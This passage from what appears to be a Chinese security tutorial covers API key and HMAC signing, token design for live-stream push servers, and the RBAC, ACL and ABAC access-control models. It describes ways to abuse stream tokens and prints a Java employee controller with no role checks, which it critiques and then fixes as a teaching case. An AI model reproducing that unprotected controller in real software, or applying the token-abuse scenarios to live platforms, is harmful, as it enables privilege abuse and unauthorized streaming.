一旦 API Key 或 Secret 泄露，攻击者仍然可以冒充合法调用方发起请求；如果再缺少 timestamp、nonce 这类机制，请求还可能被重放。

`API Key + Secret + HMAC`的实践下，很多可能最会从降低`api key`的泄露的角度去防护，但是很多时候并非某种意义上算法上的闭环的防止。

具体方案可能是，这个`api key`，平台在生成之后，给用户看过一次之后，就销毁掉，数据库里面不会存它的原文，会像密码一样存哈希值。

再比如推荐再https的情况之下使用……

这些操作就像，下雨了，我给你多带一些帽子，祈祷雨水不要打湿所有的帽子。而不是给你一把伞，或者让你去早一条封闭式回廊。

这里面存在的一种隐藏意思是`It is the user's responsibility to protect the API key`，所以很多平台会有类似，提醒用户不要泄露自己的`api key`，要好好保护。嗯，这种不泄露其实不止是，不要给别人看，不要在网上传播。面对那种企业用户，也在于，比如你不要硬编码，或者用不安全的保存，传输方式使用你的`api key`。

所以，为什么没有那么安全。因为在这种使用场景之下，设计的目的就没有想让它有那么安全。


2. secret不只负责签名

上在面的案例里面，我们会觉得非常不美妙，你这不能够验证身份，这不是欺负老实人嘛。这这这……怎么听好像都不符合安全的美学啊！

那我们来看，如果`secret`不只负责签名。另一种更完整一点的方案，是平台在发放`api key`的同时，再给用户分配一个单独的`secret`。

后面用户调用 API 时，不只是把`api key`带上，而是还要用这个`secret`对请求内容做一次签名，
```
signature = HMAC(secret, method + path + body + timestamp + nonce + u……)
```
总之把能够认证身份的东西搞里头。

然后厂商拿到这个签名后，就用服务器上保存的`secret`做一个验签，确定确实是持有`secret`的合法用户的请求，允许调用。

这听起来很美妙的样子。

在不考虑用户会不会弄丢，泄露自己的`secret`的情况。我们来分析这个方案还需要做什么事情来保证安全。

这……你既然要让用户算签名，嗯，也行，也许用户本身就是开发软件的吧，或者想办法配备一下。但既然如此，算法得公开统一吧，不然用户怎么算，大家根本没法正确接入。

而在这种前提之下，每个用户得`secret`就不能统一了吧？不然一个合法的用户，可以拿着一个`secret`去不合法地重放，伪造，使用其他用户地`api key`，这就不合理了吧。

既然每个用户的`secret`不太一样，那是不是得用一个专门得数据库表来存？当时比如根据用户id来对着查，找到对应得`secret`进行验证。

先不谈那种被高频率调用的api这样搞的开销问题。另一个很大的问题是，`secret`这种机密的东西，总不能随便放着吧？管理上会有点麻烦。

因此，很多情况下一些API提供方还是只会提供`api key`，因为如果给用户提供`secret`的话，系统会变重很多。

3. 来点非对称加密？比如RSA/ECDSA

其实和2是一样的情况，安全是一个问题，有没有必要这么安全又是另一个问题。

一方面，非对称加密的开销会更大点，另一方面，证书的颁发和管理又是另一个问题。

这个地方，之后有时间再详细讨论吧。

4. 更安全一点的场景？

那可能要求：
- mTLS 双向认证
- 证书体系
- 专线 / VPN / 固定网络边界
- 设备指纹 / 机器身份
- 硬件密钥保护
- 请求级审批或多因子确认
- 细粒度白名单
- 短期令牌替代长期密钥
- 更强的审计与追责机制


#### 3.9.2 微服务下场景


相比上面两个相对简单的场景，更加复杂的其实是微服务框架下的场景。这个时候关注的是，这个调用方服务到底是不是合法服务、有没有权限调这个接口、请求有没有被篡改、能不能被重放。

在复杂的系统之中，有很多个微服务，微服务之间存在着诸多的调用链。处理鉴权问题，其实是相当复杂的。因此本小节注意做一个引入，我们来理解，着究竟是一个什么场景。而真的，想要理解在复杂系统下的接口鉴权问题，这必然还是要到实际的生产系统之中去观察，而且需要看的很多。

我们就就线上小说平台来对比两个场景：

- 老式平台：这类系统通常会设计不同模块，但模块之间并非真正独立。可能存在供作者使用的后台、供编辑使用的后台，以及供读者使用的阅读功能。这些功能在项目结构上可能分布在不同文件夹，但底层通常共享同一个核心系统，甚至使用同一个数据库。
    - 更具体地说，例如作者更新文章后，将内容推送到首页时，可能会调用读者模块的功能。在这种情况下，这种调用很可能只是跨包调用了一个函数，并未真正涉及独立的服务接口或鉴权机制。
- 在更现代的系统：这种系统同样会区分作者端、编辑端和读者端，但这种区分通常不只是体现在代码目录上，而是会进一步落实为独立服务、独立接口，甚至独立的数据存储。模块之间的交互，不再主要依赖内部函数调用，而更多依赖接口调用、消息通知或事件同步。
    - 更详细而言就是，比如作者更新文章之后，要把内容展示到读者首页，这个过程往往不是直接调用读者模块中的某个函数，而是由作者侧系统通过明确的服务接口或异步消息机制，把变更通知给读者侧系统，再由读者侧完成首页刷新或内容分发。此时，系统也更需要单独校验调用方身份、接口访问权限，以及是否满足具体业务条件。

在老式系统中，API 调用者通常就是某个用户角色，因此鉴权逻辑相对简单：只需要判断角色是否有权限访问接口。

而在现代系统中，API 调用者可能是前台用户、代表用户的微服务、系统内部任务，甚至第三方应用。不同调用主体的身份、凭证、权限边界和业务条件各不相同，因此接口鉴权也相应变得复杂：不仅要验证“是谁”，还要判断“能否在当前上下文下访问特定资源”。

比如，小明同学想要在A网站上查看一篇自己买过的小说，故事会变成这样：

小明同学通过前台阅读服务A去查自己买过的小说，但是这一部分数据事实上并不归前台阅读服务A管理，它拿到小明的授权之后，于是去调用订单/权益服务B，查询小明同学的订阅数据，返回给小明。听起来像一个OAuth2？一些情况下也确实是基于OAuth2实现的。

再举一个后台任务的例子：在小说平台中，结算模块每天凌晨十二点后，需要对作者的稿费和作品人气进行结算。为了完成这项任务，它可能需要调用多个服务：排行榜模块，作品管理服务，作者管理服务，订单/权益服务……

然后，有同学可能会说：这些不都是内部服务吗？要么跑在内网里，要么部署在云平台上，云服务提供商也会提供一定的安全能力，那是不是就没有必要再专门做鉴权了？

事实上，很多时候并不能这样理解。

首先，这些服务未必真的处在传统意义上的“公司内网”中。很多公司本身就没有严格意义上的自建内网、机房和物理服务器，而是直接使用云厂商提供的计算、网络和存储资源来部署系统。即使从拓扑上看，这些服务似乎位于“内部网络”，它们也往往只是处在某个云上的私有网络、VPC 或容器集群之中，而不是一个天然可信、可以完全不做防护的环境。

其次，云厂商当然会提供一定的安全能力，但这些能力通常解决的是外围安全或基础设施安全问题。比如防火墙、安全组、WAF，或者主机安全检测、恶意程序检测、入侵告警之类的机制。它们主要防的是非法流量、常见攻击、异常行为，或者主机层面的安全风险。

但这并不能够完全解决我们面对的安全问题。像防火墙一类的安全措施，解决的是流量应不应该进来，但是不会解决内网中的一个微服务调用另一个微服务是否是合法的这个问题。而且可以看出来，我们常常会有一种错觉就是，内网之中的互相调用通常是合法的。但一些学过SSRF的同学会知道，一切并非如此。

在小说平台的故事里面，作品管理服务调用审核服务这看起来是合理的，前台阅读服务调用作品管理服务也是合理的。但是支付服务，或者前台阅读服务调用审核服务就不太合理了。


**因此这一部分，常常不是代码的问题，而是整个鉴权的架构，策略设计的是否合理，接口对于的`token`设计和管理是否安全的问题。**

因为无法列举所有的情况，我们仅以两个例子说明一下。

##### 直播推流接口的鉴权

现在小明同学要在A平台开播了，从他打开A平台app，到观众看到他直播，发生了什么？

```txt
[主播客户端] 
       |
       | 1. 登录账号
       v
[业务认证服务器]
       | 2. 校验账号身份 & 开播资格
       | 3. 签发临时推流凭证 (stream key / token)
       v
[主播客户端] 
       | 4. 使用 stream key/token 构造推流 URL
       v
[推流服务器 / RTMP/RTC/SRT]
       | 5. 握手阶段验证 token 是否有效
       |    - 检查签名
       |    - 检查过期时间
       |    - 可选：检查 IP / 设备绑定
       v
[推流接入成功] 
       |
       | 6. 推流数据开始上传
       v
[观众观看│ App/Web/H5/CDN] 
```

那么，在这个故事里面，小明有没有资格开播，取决于第二步业务认证服务器。业务认证服务器，通过账号相关的信息来判断开播资格。如果这一步被绕过了，就会导致没有资格开播的人，开播。

而推流服务器推不推流，则取决于校验主播的`stream key/token`是否通过。


我在网络上找了一些有关直播推流架构设计的文章
1. [直播系统源码，架构如何设计](https://cloud.tencent.com.cn/developer/article/2580838)
2. [5分钟搞定直播安全：ZLMediaKit的RTMP推流Token鉴权实战指南](https://blog.csdn.net/gitblog_00967/article/details/153073248)
3. [token鉴权的生成方法与使用](https://help.aliyun.com/zh/live/token-based-authentication)
4. [LiveQing直播点播流媒体OBS推流直播如何获得接口校验token视频校验streamToken及配置token有效期](https://juejin.cn/post/6948649250246885413)

里面都讲了一些，类似场景下应该如何设计，流程是什么，token要怎么校验。

比如，你可以用HMAC-SHA256来设计这个`token`。

一种常见的做法是：将用户账户（user_id）、房间号（room_id）、过期时间（expire_timestamp） 等关键字段用分隔符拼接，再加上 HMAC 签名。例如：
```code
plaintext = roomId|timestamp|userId
sig = HMAC-SHA256(plaintext, secretKey)
token = base64(plaintext + "|" + sig)
```

推流接入层收到 token 后，验签过程可以借鉴 JWT 的标准流程:
1. 解码：将 token 按格式解析，提取出 payload（房间号、过期时间、用户 ID）和签名部分。
2. 校验签名：使用服务端持有的相同 secretKey，对 payload 重新计算 HMAC-SHA256，与 token 中的签名进行比对。如果不等，说明 token 被篡改，直接拒绝推流。
3. 校验过期时间：检查当前时间是否在 expire_timestamp 之前。若已过期，即使签名正确也要拒绝。
4. 校验数据一致性：验证 payload 中的 user_id 是否与当前推流的账号一致，room_id 是否与该主播允许推流的房间匹配（防止跨房间推流）。此外，还可以添加 IP 绑定、设备指纹等额外校验维度。
5. 检查状态：验签通过后，推流服务器应额外向业务后台查询当前用户和房间的风控状态、是否被封禁或暂停权限，确保实时性。

在前文之中，我们已经提及了，这些必要性的过程，如果出现缺省，都会带来不同程度的安全问题。这里不再赘述。

另外一些问题，也是上面的四篇博客之中，并没有重点关注的问题。可能我们也需要考虑一下。

那就是`token`的撤销机制。在一个默认有效期为24小时的`token`之中。试想下面的场景

1. 小明下播后，如果平台没有把该`token`绑定到“本次直播会话”，也没有在下播时立即失效或轮换，那么在`token`仍未过期的时间窗口内，它可能仍可用于重新发起推流。

2. 小明违规了，他的直播间被封禁，不允许继续播了。但是`token`却没有被拉黑，且推流服务器在收流时只校验 token 的签名、过期时间或所属 userId，而不回查该 userId 当前是否仍具备开播资格。那么如果后续，小明还能够拿着这个`token`用脚本走推流服务器继续推流。

3. 如果平台允许一次次开播时不断签发新的、彼此都仍有效的`token`（不失效旧的），而这些`token`又没有和“当前有效直播会话”做唯一绑定，也没有限制并发推流数量，那么小明可以通过不断地开播，下播，开播，下播……积累多个仍在有效期内的 token，并尝试并发发起多路推流。

4. 一种不太幸运的情况：服务器拿到`token`之后，确实做了验签，校验`token`之中的，和报文携带的`userid`是否是一致的，该`token`是否是合法的。但是忘记去校验登录状态凭证（例如JWT,sessionid）中的`userid`是否和前面两个`userid`等同。结果是，小明可以把自己生成的合法 token 分发给其他账号，让这些账号在客户端带上`token`和自己的登录凭证去推流，绕过平台限制，推流服务器仍然认为他们是合法用户，从而可能进行非法直播。


因此在这种场景下，从安全的角度上考虑，仅仅注意上面引用的四篇文章中的内容，其实还不太足够的。还需要附加考虑：
- 停播/封禁/意外中断等情况下的`token`吊销机制：已发放的 token 必须能被即时撤销，否则即便主播被禁止开播，旧 token 仍可能被滥用。
- 同一用户持有`token`数量的管理：理论上，一个用户可能生成多个 token（尤其是短期 JWT）。虽然完全限制数量较难，但如果第一条“及时吊销旧 token”做得好，这个问题基本上可以解决。
- 需要验证`token`的归属，但并不是验证`token`属于报文中的`userid`，而是要和登录状态下的`userid`对应，比如`JWT token`，`sessionid`中的。

>特别是内容平台上，推流接口是相当敏感的。鉴权要是出现问题，容易搞出大事故来。比如黑灰产攻击之类的……


##### 一些微服务下的鉴权架构








#### 3.9.3 身份认证 vs 接口鉴权：为什么在简单系统里看起来像同一回事？

这个也不算是错觉。

因为在很多有访问控制模型的系统里面，特别是一些简单/低复杂度的系统，一些教学系统之中，用的都是RBAC(基于角色的访问控制)。

也就是说，你是用户，于是你有用户的权限，可以使用用户的接口，你就能够下单，能够买单，但是你不能够操作后台财务系统。

你是管理员，于是你就可以有管理员的权限，可以使用管理员的接口，比如拉黑某客户，添加/删除新的操作员。

在这样的系统之中，你能够做什么，都是和你是什么角色所绑定的。而认证，干的事情就是证明你是“谁”。于是此时，我们会感觉，好像身份认证和接口鉴权或者有些时候是授权，看起来好像是一个东西。

而换一个场景。比如，我们为付了钱的用户，提供看新上线的大片的服务。

在登录验证的时候，很显然，我们不会为付了钱的用户，去提供一个单独的验证方式。还是，比如登录完了之后，正常下发一个JWT token，这个JWT token在校验的过程之中和普通用户的其实没有什么区别。

而当用户要访问要看《XXX》大片的接口时，这个接口则需要单独做一个校验，看用户是不是为这个大片付费了的。如果付了费，我们就允许他访问。或者为了在一段时间内，维持允许他访问，不做过多的查询数据库校验的方式，我们还可以为这个接口给他发一个短期的`api key`，`sessionid`，`jwt token`之类的。

更加贴切的一种场景下，比如我使用某个大模型平台，要用他们的API。我登入到该平台拿到的身份认证凭证，和我使用API拿到的`api key`，肯定不是一个东西。

比较在这种场景下，我登录了又不代表我充钱了，更不代表我有权限访问大模型的API。需要对于这个接口，另外再进行验证。



### 3.10 访问控制策略

在实际系统建设中，安全问题并不总是来源于传统意义上的“漏洞”。很多时候，即使系统不存在明显的 SQL 注入、XSS、命令执行等安全缺陷，仍然可能因为访问控制策略设计不合理而带来严重风险。

访问控制问题的危险之处在于，它往往不是“系统被黑了”，而是“系统本来就允许了不该允许的行为”。这种问题更偏向业务逻辑与权限架构层面，一旦设计失当，造成的后果同样可能非常严重，包括越权操作、敏感数据泄露、误删除关键数据，甚至引发内部人员滥用权限等问题。

例如，在一个电商后台管理系统中，如果只设置了一类“后台操作员”角色，并默认该角色可以操作商品、订单、用户、营销、财务、权限分配等所有功能，那么从表面上看，这种设计似乎并不会直接引发典型的 Web 攻击。但从实际业务管理和企业内控的角度来看，这样的权限划分显然是不合理的。

原因在于，不同岗位的职责本身就应当有所区分。负责商品运营的人员不一定需要查看财务数据，客服人员不应拥有修改系统配置的能力，普通运营人员更不应具备账号权限分配、日志删除等高危操作权限。如果系统将这些能力全部集中到同一类角色中，就会导致权限过大、职责不清、审计困难等问题。一旦账号泄露，或内部人员存在误操作、滥用操作，影响范围也会被显著放大。

因此，在系统设计中，访问控制策略不应仅仅满足“能用”，还应满足最小权限原则、职责分离原则以及便于审计和扩展的要求。常见的访问控制模型包括 RBAC、ABAC、ACL，以及在云平台和 SaaS 系统中经常需要考虑的多租户权限模型。

下面是一个有趣的案例。

这里是登录认证，我们可以看到有两种角色和权限，user和admin
```java
    /**
     * 注册自定义拦截器
     *
     * @param registry
     */
    protected void addInterceptors(InterceptorRegistry registry) {
        log.info("开始注册自定义拦截器...");
        registry.addInterceptor(jwtTokenAdminInterceptor)
                .addPathPatterns("/admin/**")
                .excludePathPatterns("/admin/employee/login");

        registry.addInterceptor(jwtTokenUserInterceptor)
                .addPathPatterns("/user/**")
                .excludePathPatterns("/user/user/login")
                .excludePathPatterns("/user/shop/status");
    }
```
然后我们看员工管理模块。
先不说，存在的水平越权，logout后并没有真正注销`JWT token`的问题。
我们观察在这个权限机制下，任何一个后台操作员，可以随意禁用，启用其他员工的账号，还可以随意删除别人的账号，创建一个新的账号。这肯定是不太合理的。
```java
/**
 * 员工管理
 */
@RestController
@RequestMapping("/admin/employee")
@Slf4j
@Tag(name = "EmployeeController", description = "员工管理")
public class EmployeeController {

    @Autowired
    private EmployeeService employeeService;
    @Autowired
    private JwtProperties jwtProperties;

    /**
     * 登录
     *
     * @param employeeLoginDTO
     * @return
     */
    @Operation(summary = "登录")
    @Parameters({
            @Parameter(name = "employeeLoginDTO", description = "登录信息", required = true)
    })
    @PostMapping("/login")
    public Result<EmployeeLoginVO> login(@RequestBody EmployeeLoginDTO employeeLoginDTO) {
        log.info("员工登录：{}", employeeLoginDTO);

        Employee employee = employeeService.login(employeeLoginDTO);

        // 登录成功后，生成jwt令牌
        Map<String, Object> claims = new HashMap<>();
        claims.put(JwtClaimsConstant.EMP_ID, employee.getId());
        String token = JwtUtil.createJWT(
                jwtProperties.getAdminSecretKey(),
                jwtProperties.getAdminTtl(),
                claims);

        EmployeeLoginVO employeeLoginVO = EmployeeLoginVO.builder()
                .id(employee.getId())
                .userName(employee.getUsername())
                .name(employee.getName())
                .token(token)
                .build();

        return Result.success(employeeLoginVO);
    }

    /**
     * 退出
     *
     * @return
     */
    @PostMapping("/logout")
    public Result<String> logout() {
        return Result.success();
    }

    /**
     * 新增
     *
     * @param employeeDTO
     * @return
     */
    @PostMapping
    public Result<String> save(@RequestBody EmployeeDTO employeeDTO) {
        log.info("新增员工：{}", employeeDTO);
        employeeService.save(employeeDTO);
        return Result.success();
    }

    /**
     * 启用/禁用
     * 
     * @param status
     * @param id
     * @return Result<String>
     */
    @PostMapping("/status/{status}")
    public Result<String> startOrStop(@PathVariable Integer status, long id) {
        log.info("员工启用/禁用：{}, {}", status, id);
        employeeService.startOrStop(status, id);
        return Result.success();
    }

    /**
     * 根据id查询员工
     * 
     * @param id
     * @return Result<Employee>
     */
    @GetMapping("/{id}")
    public Result<Employee> getById(@PathVariable long id) {
        log.info("根据id查询员工：{}", id);
        Employee employee = employeeService.getById(id);
        return Result.success(employee);
    }

    /**
     * 修改
     * 
     * @param employeeDTO
     * @return Result<String>
     */
    @PutMapping
    public Result<String> update(@RequestBody EmployeeDTO employeeDTO) {
        log.info("修改员工：{}", employeeDTO);
        employeeService.update(employeeDTO);
        return Result.success();
    }

}
```

#### 3.10.1 RBAC(Role-Based Access Control)

RBAC，即基于角色的访问控制，是当前企业系统中最常见的一种权限管理模型。其核心思想不是直接把权限授予用户，而是先定义若干角色，再将权限赋予角色，最后将用户分配到对应角色中。

其基本关系可以概括为：
```java
用户（User） → 角色（Role） → 权限（Permission）
```

在上面一个电商外卖系统里面，合理的设计可能是：
（1）小店的话至少要区分管理员和普通操作员
```
超级管理员：可以管理所有员工账号、角色和系统配置，用于紧急运维或权限调整，日常业务操作不必使用。
操作员：负责日常业务，如商品、订单、客户服务
```
然后在实现方面，不能指望杂spring security的config部分一次配全。比如可以像这样来写
```java
@PreAuthorize("hasAuthority('EMPLOYEE_MANAGE')")
@PostMapping
public Result<String> save(@RequestBody EmployeeDTO employeeDTO) { ... }

@PreAuthorize("hasAuthority('EMPLOYEE_MANAGE')")
@PostMapping("/status/{status}")
public Result<String> startOrStop(@PathVariable Integer status, long id) { ... }

@PreAuthorize("hasAuthority('EMPLOYEE_MANAGE')")
@PutMapping
public Result<String> update(@RequestBody EmployeeDTO employeeDTO) { ... }

@PreAuthorize("hasAuthority('EMPLOYEE_VIEW')")
@GetMapping("/{id}")
public Result<Employee> getById(@PathVariable long id) { ... }
```
对于更大型的电商后台，可能就需要更加复杂的权限设计
```
超级管理员
人事管理员
审计员
普通后台操作员
业务管理员
权限管理员 / 安全管理员
……
```


#### 3.10.2 ACL（Access Control List）

即访问控制列表，其核心思想是：在资源对象上直接记录“谁可以做什么”。
例如，一个文件、一个接口或一条数据记录上，可以明确列出哪些用户可以读取、哪些用户可以修改、哪些用户被拒绝访问。

比如像这个样子
```
文件：salary.xlsx

允许：
- Alice：读/写
- Bob：只读
- Charlie：拒绝
```
Linux 文件权限其实就是 ACL 的简化版。


ACL 的优点是直观、简单，适合资源数量较少、权限关系相对固定的场景。例如操作系统文件权限、某些文档共享系统权限控制等，都可以视为 ACL 的典型应用。

但 ACL 的缺点也很明显：当用户和资源规模增长后，维护成本会迅速上升。特别是在大型业务系统中，如果大量资源都需要分别维护一份访问名单，就很容易变得混乱，而且不利于统一管理。

比如一百万个文件，十万个用户。这个时候每个文件维护一个访问控制列表，而且还巨长……现在，磁盘不用干别的事情了，只需要存一百万个访问控制列表了……

在上面的外卖后台例子里面，能不能够用ACL解决呢？其实也能够的。比如像这个样子
| 资源   | 用户 | 权限                                    |
| ---- | -- | ------------------------------------- |
| 员工管理 | 小明 | view, create, update, enable, disable |
| 员工管理 | 小红 | view                                  |
| 员工管理 | 小张 | view                                  |
| 订单管理 | 小红 | view, update                          |
| 商品管理 | 小红 | view, update                          |
| 商品管理 | 小明 | view, create, update, delete          |



#### 3.10.3 ABAC（Attribute-Based Access Control）

即基于属性的访问控制，更强调通过规则进行动态授权。ABAC 不再单纯判断“你是谁”，而是进一步判断：
- 你具有什么属性；
- 资源具有什么属性；
- 当前操作是什么；
- 当前环境是否满足条件。
这听起来像是一个规则匹配？确实是的，ABAC非常适合做规则匹配
比如像这个样子：
```
允许访问，当：
- 用户部门 = finance
- 用户级别 >= P7
- 时间在工作时间
- IP 来自公司内网
```
```
{
  "effect": "allow",
  "condition": {
    "department": "finance",
    "level": "P7+",
    "time": "9:00-18:00"
  }
}
```
```
{
  "Effect": "Allow",
  "Action": "s3:GetObject",
  "Resource": "*",
  "Condition": {
    "StringEquals": {
      "aws:PrincipalTag/Department": "Finance"
    }
  }
}
```

然后以上面外卖平台的例子来分析

比如我们有这些用户
- 小明（主管）
    - 部门：运营
    - 职位：主管
    - 门店：全部门店

- 小红（后台打包员）
    - 部门：仓库
    - 职位：打包员
    - 门店：门店 A
- 小张（骑手管理员）
    - 部门：配送
    - 职位：调度员
    - 门店：门店 B


然后一条规则如下
```
规则 1：
允许操作：view, update, enable/disable
条件：
  用户.position == '主管'
  OR (用户.position == '打包员' AND resource.store == 用户.store AND resource.resource_type == '订单')
```
这意味着
- 小明（主管）可以操作所有门店的员工信息
- 小红（打包员）不能操作员工信息，只能操作自己门店的订单或配送任务

再比如
```
规则 2：
允许操作：view, update
条件：
  用户.department == resource.department
  AND resource.store == 用户.store
```
- 小红只能查看和更新自己门店的订单
- 小张只能调度自己门店的配送任务

```
规则 3：
禁止操作：delete, enable/disable
条件：
  resource.sensitive == true
  AND 用户.seniority < 5
```
- 只有资深主管（seniority >= 5）才能进行高风险操作，如删除账号或启用/禁用员工


对比来说，三种方案的适配情况如下
| 特性    | ACL     | RBAC            | ABAC                   |
| ----- | ------- | --------------- | ---------------------- |
| 核心思想  | 资源挂名单   | 用户挂角色           | 属性 + 规则                |
| 权限分配  | 资源 → 用户 | 角色 → 权限，用户 → 角色 | 动态计算                   |
| 灵活性   | 低       | 中               | 高                      |
| 可扩展性  | 差       | 好               | 强                      |
| 适合场景  | 小系统     | 企业系统            | 云原生 / 多租户 / Zero Trust |
| 动态控制  | 差       | 差               | 强                      |
| 管理复杂度 | 低       | 中               | 高                      |



#### 3.10.4 多租户权限


